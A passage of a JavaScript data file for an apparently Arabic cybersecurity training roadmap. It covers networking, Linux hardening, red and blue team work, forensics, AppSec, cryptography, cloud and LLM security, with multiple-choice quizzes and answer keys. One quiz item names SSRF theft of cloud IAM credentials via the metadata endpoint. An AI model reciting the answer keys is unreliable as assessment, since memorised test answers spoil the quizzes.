(function () {
  "use strict";

  const SPECIALIZATIONS = [
    {
      id: "networking",
      order: "01",
      title: "الشبكات وبروتوكولات الحزم العميقة",
      en: "Networking & Deep Packet Protocols",
      accent: "cyan",
      duration: "6 أسابيع",
      summary: "فهم دقيق لانتقال الحزم عبر طبقات OSI وTCP/IP، تقسيم الشبكات CIDR، تشريح رؤوس البروتوكولات، ورصد الشذوذ الشبكي عبر تحليل حزم PCAP.",
      tiers: [
        {
          level: "مبتدئ",
          enLevel: "Beginner",
          skills: ["نموذج OSI والطبقات السبع مقابل TCP/IP", "حساب الشبكات الفرعية IPv4 وCIDR", "المصافحة الثلاثية TCP (SYN / SYN-ACK / ACK)", "أساسيات DNS وDHCP وARP"],
          workflow: "رسم طوبولوجيا شبكة محلية معزولة وتتبع حزم ICMP وARP لفهم مسار الإطارات بين المبدل والموجه.",
          certs: ["CompTIA Network+", "Cisco CCST Networking"]
        },
        {
          level: "متوسط",
          enLevel: "Intermediate",
          skills: ["تحليل جلسات TCP وHTTP وDNS في Wireshark", "كشف هجمات ARP Spoofing وDNS Poisoning", "تطبيق VLAN Segmentation وACL", "تشخيص تأخر الشبكة وفقدان الحزم"],
          workflow: "التقاط ملف pcapng عبر TShark ثم عزل جلسات HTTP المشبوهة واستخراج مؤشرات المسح الشبكي.",
          certs: ["Cisco CCNA", "Wireshark WCNA"]
        },
        {
          level: "محترف",
          enLevel: "Pro",
          skills: ["تحليل تشفير TLS 1.3 ومصافحة JA3/JA4", "رصد أنفاق DNS Tunneling والاتصال الخفي C2", "هندسة شبكات Zero Trust وMicro-Segmentation", "كتابة محللات حزم مخصصة بـ Python وScapy"],
          workflow: "تشريح ترافيك مشبوه لاكتشاف قنوات C2 المخفية داخل استعلامات DNS وحظرها على مستوى البوابة.",
          certs: ["CCNP Security", "GIAC GNFA"]
        }
      ],
      quiz: [
        { q: "ما هي الطبقة المسؤولة عن العنونة المنطقية IP وتوجيه الحزم في نموذج OSI؟", opts: ["طبقة ربط البيانات", "طبقة الشبكة (Network)", "طبقة النقل", "طبقة الجلسة"], ans: 1, exp: "الطبقة الثالثة (Network Layer) تتولى التوجيه المنطقي وعناوين IP عبر الموجهات." },
        { q: "كم عدد عناوين الأجهزة القابلة للاستخدام في شبكة فرعية بقناع /26؟", opts: ["64 عنوانًا", "62 عنوانًا", "30 عنوانًا", "126 عنوانًا"], ans: 1, exp: "القناع /26 يترك 6 بتات للأجهزة: 2^6 - 2 = 62 عنوانًا بعد طرح عنوان الشبكة والبث." },
        { q: "أي علم (Flag) في حزمة TCP يبدأ طلب إنشاء اتصال جديد في المصافحة الثلاثية؟", opts: ["ACK", "RST", "SYN", "FIN"], ans: 2, exp: "يبدأ العميل الاتصال بإرسال حزمة SYN، ثم يرد الخادم بـ SYN-ACK." },
        { q: "أي بروتوكول يربط عنوان IP بعنوان MAC الفيزيائي داخل الشبكة المحلية LAN؟", opts: ["DNS", "ARP", "BGP", "SNMP"], ans: 1, exp: "بروتوكول ARP (Address Resolution Protocol) يترجم IPv4 إلى عنوان MAC." },
        { q: "ما المؤشر الشبكي الأبرز على وجود قناة DNS Tunneling لتهريب البيانات؟", opts: ["استعلامات قصيرة لـ A record", "نطاقات فرعية طويلة جدًا وعالية الإنتروبيا متكررة نحو نطاق واحد", "استخدام المنفذ 443", "وجود سجل SPF"], ans: 1, exp: "تهريب البيانات عبر DNS يولّد تسميات فرعية طويلة ومشفرة بترميز Hex أو Base32." }
      ]
    },
    {
      id: "linux",
      order: "02",
      title: "تقوية نواة لينكس وأتمتة Bash",
      en: "Linux Kernel Hardening & Bash Automation",
      accent: "emerald",
      duration: "5 أسابيع",
      summary: "إدارة الصلاحيات الدقيقة في أنظمة Linux، تحصين خوادم الإنتاج والنواة عبر sysctl وجدران الحماية، وبناء سكربتات Bash لأتمتة التدقيق الأمني.",
      tiers: [
        {
          level: "مبتدئ",
          enLevel: "Beginner",
          skills: ["بنية نظام الملفات القياسي FHS", "صلاحيات chmod وchown والمجموعات", "إدارة العمليات والخدمات عبر ps وsystemd", "مراقبة المنافذ المفتوحة بـ ss -tulnp"],
          workflow: "مراجعة مستخدمي الخادم وتعطيل الحسابات غير الضرورية وضبط صلاحيات ملفات الإعداد الحساسة.",
          certs: ["CompTIA Linux+", "LPI Linux Essentials"]
        },
        {
          level: "متوسط",
          enLevel: "Intermediate",
          skills: ["تحصين خدمة SSH والمفاتيح العامة فقط", "بناء قواعد جدار الحماية iptables وnftables", "كشف ملفات SUID/SGID الخطرة", "تحليل السجلات بـ grep وawk وjournalctl"],
          workflow: "كتابة سكربت Bash يومي يحلل /var/log/auth.log ويرسل تنبيهًا عند رصد محاولات تخمين SSH.",
          certs: ["LPIC-1", "Red Hat RHCSA"]
        },
        {
          level: "محترف",
          enLevel: "Pro",
          skills: ["ضبط معاملات النواة الأمنية عبر sysctl", "تفعيل سياسات AppArmor وSELinux", "مراقبة استدعاءات النظام عبر auditd وeBPF", "التحقق من الامتثال لمعايير CIS Benchmarks"],
          workflow: "تطبيق ملف تحصين CIS كامل على خادم إنتاج مع قواعد auditd لمراقبة تعديلات /etc/passwd وsudoers.",
          certs: ["RHCE", "GIAC GCUX"]
        }
      ],
      quiz: [
        { q: "ماذا تمنح الصلاحية الرقمية chmod 600 على ملف المفتاح الخاص ~/.ssh/id_ed25519؟", opts: ["قراءة للجميع", "قراءة وكتابة للمالك فقط دون أي صلاحية للآخرين", "تنفيذ للمجموعة", "حذف تلقائي"], ans: 1, exp: "الرقم 6 يعني قراءة+كتابة للمالك (4+2)، والأصفار تمنع المجموعة وبقية المستخدمين كليًا." },
        { q: "أي أمر يعرض المنافذ المفتوحة المستمعة TCP/UDP مع اسم العملية ورقم PID؟", opts: ["df -h", "ss -tulnp", "uname -a", "cat /etc/hosts"], ans: 1, exp: "الأمر ss -tulnp يعرض منافذ الاستماع TCP/UDP بشكل رقمي مع تفاصيل العملية." },
        { q: "ما الخطر الأمني عند العثور على ملف تنفيذي غير موثوق يحمل بت SUID (4000) ومملوكًا لـ root؟", opts: ["بطء القرص", "إمكانية استغلاله لرفع الصلاحيات إلى root", "تعطل الشبكة", "فقدان التوقيت"], ans: 1, exp: "ملفات SUID تُنفذ بهوية مالكها، وإذا كان المالك root فقد تتيح تصعيد الصلاحيات." },
        { q: "أي أداة في Linux تفحص استدعاءات النظام وتعديلات الملفات الحساسة على مستوى النواة؟", opts: ["nano", "auditd", "curl", "scp"], ans: 1, exp: "نظام auditd يوثق أحداث النواة واستدعاءات النظام وتعديلات الملفات الحساسة بدقة." },
        { q: "أي ملف يُستخدم لتعديل معاملات الحماية في نواة Linux مثل منع IP Forwarding وحماية SYN Flood؟", opts: ["/etc/sysctl.conf", "/etc/fstab", "/etc/resolv.conf", "/etc/motd"], ans: 0, exp: "إعدادات sysctl تتحكم في سلوك الشبكة والذاكرة وحماية النواة أثناء التشغيل." }
      ]
    },
    {
      id: "redteam",
      order: "03",
      title: "الفريق الأحمر واختبار اختراق الويب والشبكات",
      en: "Red Team, Web & Network Penetration Testing",
      accent: "indigo",
      duration: "10 أسابيع",
      summary: "منهجية اختبار الاختراق الأخلاقي المصرح به وفق معيار PTES: من الاستطلاع وتحديد سطح الهجوم إلى استغلال الثغرات ورفع الصلاحيات وتوثيق الإصلاحات.",
      tiers: [
        {
          level: "مبتدئ",
          enLevel: "Beginner",
          skills: ["قواعد الاشتباك القانونية Scope & RoE", "الاستطلاع السلبي OSINT وجمع النطاقات", "مسح المنافذ والخدمات باستخدام Nmap", "فهم طلبات واستجابات HTTP في Burp Suite"],
          workflow: "تخطيط سطح الهجوم لبيئة مختبر محلية عبر Subfinder وNmap وتوثيق كل منفذ وخدمة مفتوحة.",
          certs: ["INE eJPT", "CompTIA PenTest+"]
        },
        {
          level: "متوسط",
          enLevel: "Intermediate",
          skills: ["تخمين المسارات المخفية بـ FFUF وGobuster", "اختبار ثغرات الويب SQLi وXSS وIDOR", "الفحص بالقوالب الحديثة عبر Nuclei", "استراتيجيات تصعيد الصلاحيات في Linux وWindows"],
          workflow: "إجراء تقييم اختراق شامل لتطبيق ويب تدريبي والتحقق من مسار الوصول إلى قاعدة البيانات ثم كتابة PoC.",
          certs: ["TCM PNPT", "Hack The Box CPTS"]
        },
        {
          level: "محترف",
          enLevel: "Pro",
          skills: ["عمليات الفريق الأحمر ومحاكاة الخصوم Adversary Emulation", "التفاف أدوات الحماية وتجاوز القيود الشبكية Pivoting", "تقييم الشبكات المعزولة وتعدد القفزات", "تقييم المخاطر بـ CVSS v3.1 والتقارير التنفيذية"],
          workflow: "محاكاة هجوم متكامل متعدد المراحل مع قياس زمن اكتشاف الفريق الأزرق (Purple Team Exercise).",
          certs: ["OffSec OSCP", "CRTO"]
        }
      ],
      quiz: [
        { q: "ما الخطوة الإلزامية الأولى قبل تنفيذ أي فحص اختراق نشط على أي بنية تحتية؟", opts: ["تشغيل SQLMap مباشرة", "الحصول على تفويض كتابي وتحديد نطاق العمل Rules of Engagement", "تغيير عنوان MAC", "استخدام VPN عام"], ans: 1, exp: "الاختبار الأخلاقي يبدأ حصرًا بتفويض رسمي يحدد الأنظمة المسموحة وحدود الاختبار." },
        { q: "أي أداة تُعد الأسرع لاكتشاف المسارات والمعلمات المخفية عبر قوائم الكلمات وتصفية Soft-404؟", opts: ["FFUF", "Wireshark", "ExifTool", "Volatility"], ans: 0, exp: "FFUF أداة Fuzzing سريعة تدعم تصفية أحجام ورموز الاستجابة بدقة." },
        { q: "ما الخيار في Nmap الذي يشغل السكربتات الآمنة الافتراضية مع تحديد إصدارات الخدمات؟", opts: ["-sC -sV", "-sn", "-sL", "-T0"], ans: 0, exp: "الدمج بين -sC (Default Scripts) و-sV (Service Version) معيار أساسي في التعداد." },
        { q: "ما وظيفة النفق الشبكي (Pivoting / Port Forwarding) أثناء اختبار الاختراق الداخلي؟", opts: ["حذف السجلات", "توجيه الفحص عبر جهاز مخترق مصرح به للوصول إلى شبكة داخلية معزولة", "تشفير القرص", "إيقاف DNS"], ans: 1, exp: "Pivoting يتيح الوصول لشبكات فرعية داخلية لا يمكن بلوغها مباشرة من خارج الشبكة." },
        { q: "أي مقياس عالمي يُستخدم لتقييم درجة خطورة الثغرات رقميًا من 0 إلى 10 في التقارير المهنية؟", opts: ["OSINT", "CVSS v3.1", "WHOIS", "ICMP"], ans: 1, exp: "نظام CVSS (Common Vulnerability Scoring System) يحدد شدة الثغرة بناءً على الاستغلال والأثر." }
      ]
    },
    {
      id: "blueteam",
      order: "04",
      title: "الفريق الأزرق وعمليات SOC والاستجابة للحوادث",
      en: "Blue Team, SOC Operations & Incident Response",
      accent: "cyan",
      duration: "8 أسابيع",
      summary: "بناء خط الدفاع المؤسسي، تحليل تنبيهات SIEM، ربط السجلات عبر Sysmon وSuricata، وتنفيذ دورة الاستجابة للحوادث PICERL باحترافية.",
      tiers: [
        {
          level: "مبتدئ",
          enLevel: "Beginner",
          skills: ["دورة الاستجابة للحوادث PICERL", "قراءة سجلات Windows Event IDs (4624, 4625, 4688)", "تحليل سجلات الويب Nginx وLinux auth.log", "التمييز بين الإنذار الحقيقي True Positive والكاذب"],
          workflow: "فرز تنبيهات Brute-Force في السجلات وتحديد عنوان IP المصدر وتقييم نجاح الاختراق من فشله.",
          certs: ["Blue Team Level 1 (BTL1)", "CompTIA CySA+"]
        },
        {
          level: "متوسط",
          enLevel: "Intermediate",
          skills: ["كتابة استعلامات البحث في Splunk SPL وKQL", "ضبط قواعد الكشف IDS/IPS في Suricata", "تحليل أحداث Sysmon (إنشاء العمليات واتصالات الشبكة)", "إثراء المؤشرات IOCs وربطها بمصفوفة MITRE"],
          workflow: "كتابة قاعدة SPL تكتشف تنفيذ PowerShell متبوعًا باتصال شبكي صادر خلال 60 ثانية.",
          certs: ["Microsoft SC-200", "CCD (Certified CyberDefender)"]
        },
        {
          level: "محترف",
          enLevel: "Pro",
          skills: ["هندسة قواعد الكشف المستقلة Sigma Rules", "إعداد كتيبات الأتمتة SOAR Playbooks", "احتواء الحوادث المتقدمة وعزل الأجهزة دون إتلاف الأدلة", "قيادة استقصاء الحوادث واستخلاص الدروس المستفادة"],
          workflow: "إدارة حادثة فدية محاكاة من لحظة الرصد حتى الاحتواء والاستئصال وبناء قاعدة كشف وقائية.",
          certs: ["GIAC GCIH", "BTL2"]
        }
      ],
      quiz: [
        { q: "ما هي المرحلة الأولى في دورة الاستجابة للحوادث PICERL؟", opts: ["الاحتواء Containment", "الإعداد والجاهزية Preparation", "الاستئصال Eradication", "التعافي Recovery"], ans: 1, exp: "تبدأ الدورة بالإعداد والجاهزية عبر بناء السياسات والنسخ الاحتياطي وتفعيل المراقبة قبل الحوادث." },
        { q: "في سجلات أمان Windows، على ماذا يدل الحدث Event ID 4625؟", opts: ["تشغيل النظام", "فشل محاولة تسجيل الدخول", "تثبيت طابعة", "إغلاق الجدار الناري"], ans: 1, exp: "الحدث 4625 يوثق فشل تسجيل الدخول ويساعد في كشف هجمات التخمين وPassword Spraying." },
        { q: "أي مكون يضيف مراقبة متقدمة لإنشاء العمليات وتجزئة الملفات واتصالات الشبكة في Windows؟", opts: ["Sysmon", "Notepad", "Paint", "Telnet"], ans: 0, exp: "Sysmon (System Monitor) يولّد سجلات عميقة لا غنى عنها في مراكز SOC." },
        { q: "ما الفرق الرئيسي بين IDS وIPS؟", opts: ["IDS للتنبيه السلبي فقط بينما IPS يقف في المسار ويمكنه حظر الحزم الضارة تلقائيًا", "IPS يقرأ البريد فقط", "IDS يشفر الأقراص", "لا يوجد فرق"], ans: 0, exp: "نظام IPS يعمل Inline لحجب الهجمات لحظيًا بينما يكتفي IDS بالكشف والتنبيه." },
        { q: "لماذا يوصى بعزل الجهاز المخترق شبكيًا بدل إطفائه فورًا عند بدء التحقيق؟", opts: ["لتوفير الطاقة", "للحفاظ على الأدلة المتطايرة في الذاكرة RAM والاتصالات النشطة", "لتسريع القرص", "لمسح السجلات"], ans: 1, exp: "إطفاء الجهاز يمحو الذاكرة العشوائية التي قد تحوي العمليات الخفية ومفاتيح التشفير." }
      ]
    },
    {
      id: "dfir",
      order: "05",
      title: "التحقيق الجنائي الرقمي DFIR (الذاكرة، الأقراص، آثار الشبكة)",
      en: "Digital Forensics & DFIR (Memory, Disk, Network Artifacts)",
      accent: "indigo",
      duration: "8 أسابيع",
      summary: "استخلاص الأدلة الرقمية القابلة للإثبات من تفريغ الذاكرة RAM وصور الأقراص الصلبة والملفات، مع الالتزام الصارم بسلسلة الحيازة والتحقق من التلاعب الزمني.",
      tiers: [
        {
          level: "مبتدئ",
          enLevel: "Beginner",
          skills: ["مبادئ سلسلة الحيازة Chain of Custody", "التحقق من سلامة الصور الجنائية بـ SHA-256", "فحص ترويسات الملفات Magic Bytes والبيانات الوصفية ExifTool", "استخراج الملفات المضمنة عبر Binwalk"],
          workflow: "فحص ملف مشبوه باستخدام التحقق السداسي عشري Hex وExifTool لكشف انتحال الامتداد الحقيقي.",
          certs: ["eCDFP", "Autopsy Certified"]
        },
        {
          level: "متوسط",
          enLevel: "Intermediate",
          skills: ["تحليل صور الذاكرة عبر Volatility 3 (pstree, netscan, malfind)", "تحليل الأقراص وبناء الخط الزمني Timeline عبر Autopsy وSleuthKit", "استعادة الملفات المحذوفة وتحليل $MFT وPrefetch", "كشف التلاعب بالطوابع الزمنية Timestomping"],
          workflow: "تحليل صورة ذاكرة RAM لنظام مخترق وتحديد العملية المحقونة والاتصال الشبكي الخارجي المرتبط بها.",
          certs: ["GIAC GCFE", "CHFI"]
        },
        {
          level: "محترف",
          enLevel: "Pro",
          skills: ["بناء Super Timeline عبر Plaso/log2timeline", "تحليل السجلات المتقدمة Windows Registry Hives وAmcache", "دمج أدلة الذاكرة والقرص والشبكة لإعادة بناء سيناريو الاختراق", "كتابة تقارير جنائية معتمدة قانونيًا"],
          workflow: "تحقيق جنائي متكامل يربط بين آثار الذاكرة وسجلات المتصفح والشبكة لتحديد نقطة الدخول الأولى.",
          certs: ["GIAC GCFA", "GIAC GNFA"]
        }
      ],
      quiz: [
        { q: "ما هو الغرض الأساسي من توثيق سلسلة الحيازة (Chain of Custody) في التحقيق الجنائي؟", opts: ["تسريع المعالج", "إثبات عدم العبث بالدليل الرقمي وتوثيق كل من تعامل معه لضمان حجيته القانونية", "ضغط صورة القرص", "تغيير اسم الملف"], ans: 1, exp: "سلسلة الحيازة مع بصمات SHA-256 تثبت نزاهة الدليل من لحظة الجمع حتى التقرير النهائي." },
        { q: "إذا حمل ملف امتداد .jpg لكن أول بايتين فيه هما 4D 5A (MZ)، فماذا يعني ذلك؟", opts: ["صورة عالية الدقة", "ملف تنفيذي Windows PE مُتنكر بامتداد صورة", "ملف صوتي", "وثيقة نصية"], ans: 1, exp: "الترويسة السحرية 4D 5A (MZ) تميز ملفات التنفيذ PE/EXE بينما JPEG يبدأ بـ FF D8 FF." },
        { q: "أي وحدة في Volatility 3 تكشف حقن الشيفرة أو مناطق الذاكرة التنفيذية المشبوهة داخل العمليات؟", opts: ["windows.malfind", "windows.info", "linux.ls", "banners"], ans: 0, exp: "وحدة malfind تبحث عن صفحات ذاكرة محقونة أو ذات صلاحيات تنفيذ وكتابة شاذة RWX." },
        { q: "ما هي علامة التلاعب بالطوابع الزمنية (Timestomping) في نظام ملفات NTFS؟", opts: ["تطابق التواريخ", "اختلاف واضح بين تاريخ $STANDARD_INFORMATION وتاريخ $FILE_NAME الأقدم", "كبر حجم الملف", "وجود امتداد pdf"], ans: 1, exp: "أدوات التلاعب تعدل $STANDARD_INFORMATION غالبًا وتغفل أو تعجز عن تزوير $FILE_NAME." },
        { q: "أي أداة تُستخدم لفحص الملفات الثنائية واستخراج الصور أو الأنظمة المضمنة داخل Firmware؟", opts: ["Binwalk", "Hydra", "SQLMap", "Nikto"], ans: 0, exp: "Binwalk يحلل التوقيعات داخل الملفات الثنائية ويستخرج الملفات المضغوطة والأنظمة المضمنة." }
      ]
    },
    {
      id: "appsec",
      order: "06",
      title: "أمن التطبيقات وOWASP Top 10 والبرمجة الآمنة",
      en: "Application Security, OWASP Top 10 & Secure Coding",
      accent: "emerald",
      duration: "8 أسابيع",
      summary: "تأمين التطبيقات من مرحلة التصميم عبر فهم ثغرات OWASP Top 10، إغلاق ثغرات الحقن والتحكم بالوصول، تحصين ترويسات HTTP وJWT، وأتمتة DevSecOps.",
      tiers: [
        {
          level: "مبتدئ",
          enLevel: "Beginner",
          skills: ["فهم قائمة OWASP Top 10 (A01-A10)", "إغلاق SQL Injection عبر Parameterized Queries", "منع XSS عبر Output Encoding وtextContent", "ضبط خصائص الكوكيز HttpOnly وSecure وSameSite"],
          workflow: "مراجعة نقطة تسجيل دخول وواجهة بحث وإصلاح استعلامات SQL وحقن DOM في كود التطبيق.",
          certs: ["eWPT", "APIsec Certified"]
        },
        {
          level: "متوسط",
          enLevel: "Intermediate",
          skills: ["إغلاق ثغرات Broken Access Control وIDOR في الخادم", "منع SSRF عبر قوائم السماح وحجب العناوين الخاصة", "تأمين رموز JWT والتحقق الصارم من الخوارزمية", "إعداد ترويسات CSP وHSTS وX-Frame-Options"],
          workflow: "بناء سياسة Content-Security-Policy محكمة وإضافة اختبارات صلاحية لكل مسار API.",
          certs: ["PortSwigger BSCP", "OSWE"]
        },
        {
          level: "محترف",
          enLevel: "Pro",
          skills: ["نمذجة التهديدات Threat Modeling (STRIDE)", "مراجعة الشفرة المصدرية المتقدمة Secure Code Review", "دمج SAST وDAST وSCA وSBOM في خطوط CI/CD", "تأمين سلاسل الإمداد البرمجية وتوقيع الحاويات"],
          workflow: "دمج Semgrep وTrivy داخل خط CI/CD لمنع دمج أي كود يحتوي ثغرة حرجة أو مفتاحًا مسربًا.",
          certs: ["ISC2 CSSLP", "GIAC GWEB"]
        }
      ],
      quiz: [
        { q: "ما الحل الجذري والأكثر موثوقية لمنع ثغرة SQL Injection؟", opts: ["إخفاء الأخطاء فقط", "استخدام الاستعلامات المُعدّة مسبقًا Parameterized Queries", "تشفير اسم الجدول", "استخدام POST بدل GET"], ans: 1, exp: "الاستعلامات المُعدّة تفصل بنية الأمر البرمجي عن بيانات المستخدم تمامًا." },
        { q: "أي خاصية في Set-Cookie تمنع JavaScript من قراءة رمز الجلسة عبر document.cookie؟", opts: ["Secure", "HttpOnly", "Path", "Domain"], ans: 1, exp: "HttpOnly تمنع الوصول للـ Cookie من سياق السكربتات وتقلص أثر سرقة الجلسات في XSS." },
        { q: "تتيح واجهة API جلب الفواتير عبر /api/invoice?id=105 دون التأكد من ملكية المستخدم. ما اسم الثغرة؟", opts: ["Clickjacking", "IDOR (Broken Access Control)", "SSRF", "MIME Sniffing"], ans: 1, exp: "IDOR يقع عند غياب فحص الصلاحية على مستوى الكائن (OWASP A01)." },
        { q: "أي ترويسة HTTP تمنع تضمين الموقع داخل iframe مخفي لصد هجمات Clickjacking؟", opts: ["X-Frame-Options: DENY", "Referrer-Policy", "Cache-Control", "Accept-Language"], ans: 0, exp: "X-Frame-Options: DENY أو frame-ancestors في CSP تمنع تأطير الصفحة." },
        { q: "ما الفرق بين SAST وDAST في خطوط DevSecOps؟", opts: ["SAST يفحص الشيفرة الساكنة قبل التشغيل بينما DAST يختبر التطبيق وهو يعمل", "DAST للمكتبات فقط", "SAST للشبكات فقط", "كلاهما متطابق"], ans: 0, exp: "SAST تحليل أبيض للشيفرة المصدرية، بينما DAST اختبار صندوق أسود للتطبيق المشغّل." }
      ]
    },
    {
      id: "crypto",
      order: "07",
      title: "التشفير التطبيقي والتجزئة والبنية التحتية للمفاتيح العامة PKI",
      en: "Applied Cryptography, Hashing & PKI",
      accent: "cyan",
      duration: "7 أسابيع",
      summary: "بناء أنظمة سرية وسلامة ومصادقة صحيحة رياضيًا: AES-GCM، منحنيات ECC/Ed25519، دوال Argon2id، إدارة الشهادات X.509، وTLS 1.3.",
      tiers: [
        {
          level: "مبتدئ",
          enLevel: "Beginner",
          skills: ["الفرق بين الترميز Encoding والتجزئة Hashing والتشفير Encryption", "استخدام SHA-256 للتحقق من سلامة الملفات", "فهم التشفير المتماثل AES مقابل غير المتماثل RSA", "دور Salt العشوائي في حماية كلمات المرور"],
          workflow: "حساب بصمات SHA-256 لملفات التثبيت والتحقق من فشل تخزين كلمات المرور بـ MD5.",
          certs: ["CompTIA Security+", "Cryptography I"]
        },
        {
          level: "متوسط",
          enLevel: "Intermediate",
          skills: ["التشفير المصادق عليه AEAD مثل AES-256-GCM وChaCha20-Poly1305", "تخزين كلمات المرور عبر Argon2id وbcrypt", "التوقيعات الرقمية وHMAC لمنع التلاعب", "إدارة الشهادات وسلاسل الثقة X.509 عبر OpenSSL"],
          workflow: "توليد سلطة تصديق محلية CA وإصدار شهادة خادم TLS موقعة وفحصها عبر OpenSSL.",
          certs: ["GIAC GSEC", "ISC2 SSCP"]
        },
        {
          level: "محترف",
          enLevel: "Pro",
          skills: ["تبادل المفاتيح ECDHE والسرية الأمامية Forward Secrecy في TLS 1.3", "تدوير المفاتيح وإدارة HSM وKMS السحابي", "تجنب أخطاء التنفيذ: إعادة استخدام Nonce وهجمات Padding Oracle", "مقدمة في التشفير ما بعد الكمي Post-Quantum (ML-KEM)"],
          workflow: "تدقيق تطبيق تشفيري لكشف أخطاء نمط AES-ECB أو إعادة استخدام IV واستبدالها بـ AES-GCM.",
          certs: ["ISC2 CISSP", "Applied Crypto Specialist"]
        }
      ],
      quiz: [
        { q: "لماذا لا يُعد Base64 تشفيرًا أمنيًا لحماية البيانات السرية؟", opts: ["لأنه بطيء", "لأنه ترميز قابل للعكس بدون أي مفتاح سري", "لأنه يحذف الحروف العربية", "لأنه أحادي الاتجاه"], ans: 1, exp: "Base64 مجرد تمثيل نصي للبيانات الثنائية ويمكن لأي شخص فك ترميزه فورًا." },
        { q: "ما الخوارزمية الموصى بها عالميًا اليوم لتجزئة كلمات المرور قبل تخزينها؟", opts: ["MD5", "SHA-1", "Argon2id", "AES-ECB"], ans: 2, exp: "Argon2id مقاومة لتسريع GPU وASIC وتستهلك ذاكرة وزمنًا قابلين للضبط مع Salt تلقائي." },
        { q: "ما المشكلة الجوهرية في نمط التشفير AES-ECB؟", opts: ["يحتاج إنترنت", "يكشف الأنماط المتكررة لأن الكتل المتطابقة تنتج نصًا مشفرًا متطابقًا", "لا يدعم الأرقام", "حجم مفتاحه 8 بت"], ans: 1, exp: "AES-ECB يشفر كل كتلة بشكل مستقل مما يحفظ أنماط البيانات، لذا يُستبدل بـ AES-GCM." },
        { q: "ماذا يضمن مفهوم Perfect Forward Secrecy (PFS) في بروتوكول TLS 1.3؟", opts: ["عدم الحاجة لشهادة", "عدم إمكانية فك الجلسات المسجلة سابقًا حتى لو تسرب المفتاح الخاص للخادم لاحقًا", "تسريع DNS", "إخفاء عنوان IP"], ans: 1, exp: "توليد مفاتيح جلسة مؤقتة عبر ECDHE يحمي خصوصية الاتصالات السابقة." },
        { q: "عند التحقق من صحة توقيع رقمي صادر عن جهة ما، أي مفتاح يُستخدم للتحقق؟", opts: ["المفتاح الخاص للموقع", "المفتاح العام للموقّع", "كلمة مرور المستخدم", "مفتاح AES مشترك"], ans: 1, exp: "الموقّع يستخدم مفتاحه الخاص للتوقيع، ويتحقق الجميع باستخدام مفتاحه العام." }
      ]
    },
    {
      id: "cloud-ai",
      order: "08",
      title: "أمن السحابة وأمن الذكاء الاصطناعي والنماذج اللغوية LLM",
      en: "Cloud Security & AI/LLM Security",
      accent: "indigo",
      duration: "7 أسابيع",
      summary: "تأمين البنية السحابية AWS/Azure/Kubernetes وحاويات Docker، بالإضافة إلى تأمين تطبيقات الذكاء الاصطناعي التوليدي وفق OWASP Top 10 for LLM.",
      tiers: [
        {
          level: "مبتدئ",
          enLevel: "Beginner",
          skills: ["نموذج المسؤولية المشتركة Shared Responsibility", "مبادئ IAM وأقل الصلاحيات في السحابة", "تأمين حاويات Docker وتجنب تشغيل root", "مقدمة في OWASP Top 10 for LLM Applications"],
          workflow: "تدقيق سياسة IAM وحاوية ويب للتأكد من عدم وجود صلاحيات AdministratorAccess غير مبررة.",
          certs: ["AWS Cloud Practitioner", "ISC2 CC"]
        },
        {
          level: "متوسط",
          enLevel: "Intermediate",
          skills: ["حماية خدمة Metadata السحابية IMDSv2 ضد SSRF", "تأمين كتل التخزين S3/Blob ومجموعات الأمان", "اكتشاف وصد هجمات Prompt Injection المباشرة وغير المباشرة", "تقييد تسرب البيانات الحساسة في مدخلات ومخرجات LLM"],
          workflow: "تطبيق حواجز Guardrails وفصل صلاحيات الأدوات التي يستدعيها وكيل الذكاء الاصطناعي.",
          certs: ["AWS Security Specialty", "CCSK"]
        },
        {
          level: "محترف",
          enLevel: "Pro",
          skills: ["تأمين عناقيد Kubernetes (RBAC, NetworkPolicies, Pod Security)", "تأمين مسارات RAG والتحقق من صلاحية المستندات المسترجعة", "حماية النماذج من تسميم البيانات Data Poisoning وExcessive Agency", "أتمتة الامتثال السحابي عبر Policy-as-Code (OPA)"],
          workflow: "تصميم معمارية وكيل LLM آمنة بصلاحيات قراءة مقيدة مع فحص المخرجات قبل تنفيذ أي إجراء.",
          certs: ["CKS (Kubernetes Security)", "CCSP"]
        }
      ],
      quiz: [
        { q: "ما الخطر المباشر إذا تمكن مهاجم من استغلال ثغرة SSRF على خادم سحابي يعمل بـ IMDSv1؟", opts: ["تغيير لون الموقع", "سرقة بيانات الاعتماد المؤقتة لدور IAM عبر 169.254.169.254", "تعطيل لوحة المفاتيح", "زيادة سرعة القرص"], ans: 1, exp: "خدمة Metadata في 169.254.169.254 قد تسرب مفاتيح IAM مؤقتة ما لم يُفرض IMDSv2." },
        { q: "في قائمة OWASP Top 10 for LLM، ما المقصود بهجوم Prompt Injection؟", opts: ["تحديث بطاقة الرسوميات", "تمرير تعليمات خفية تجعل النموذج يتجاهل تعليمات النظام الأصلية أو يسرب بيانات", "تشفير قاعدة البيانات", "ضغط النصوص"], ans: 1, exp: "حقن الأوامر Prompt Injection يخدع النموذج اللغوي لتنفيذ سلوك غير مصرح به." },
        { q: "ما الممارسة الأفضل لتأمين وكلاء الذكاء الاصطناعي الذين يملكون صلاحية استدعاء أدوات خارجية (Excessive Agency)؟", opts: ["منحهم صلاحية حذف قواعد البيانات", "تطبيق مبدأ أقل الصلاحيات وطلب موافقة بشرية للإجراءات الحساسة", "إزالة المصادقة", "تمرير الأسرار في الـ Prompt"], ans: 1, exp: "يجب تقييد الأدوات والصلاحيات والتحقق برمجيًا خارج النموذج من كل إجراء." },
        { q: "ما الإجراء الأساسي لحماية حاويات Docker من استغلال الهروب إلى المضيف؟", opts: ["تشغيلها بصلاحية --privileged", "استخدام مستخدم غير root وتقليل القدرات Linux Capabilities", "تخزين كلمات المرور في Dockerfile", "فتح جميع المنافذ"], ans: 1, exp: "تشغيل الحاوية بمستخدم غير جذري وإسقاط Capabilities غير اللازمة يقلص سطح الهجوم بشدة." },
        { q: "في Kubernetes، ما الكائن المسؤول عن تقييد الاتصال الشبكي بين الـ Pods؟", opts: ["ConfigMap", "NetworkPolicy", "Secret", "Ingress"], ans: 1, exp: "NetworkPolicy تتحكم في السماح أو المنع لحركة المرور بين الـ Pods والنطاقات." }
      ]
    },
    {
      id: "malware-re",
      order: "09",
      title: "تحليل البرمجيات الخبيثة والهندسة العكسية",
      en: "Malware Analysis & Reverse Engineering",
      accent: "emerald",
      duration: "10 أسابيع",
      summary: "تفكيك العينات المشبوهة في بيئات معزولة آمنة عبر التحليل الساكن والديناميكي باستخدام PEStudio وGhidra وx64dbg وفهم بنية ملفات PE واستدعاءات API.",
      tiers: [
        {
          level: "مبتدئ",
          enLevel: "Beginner",
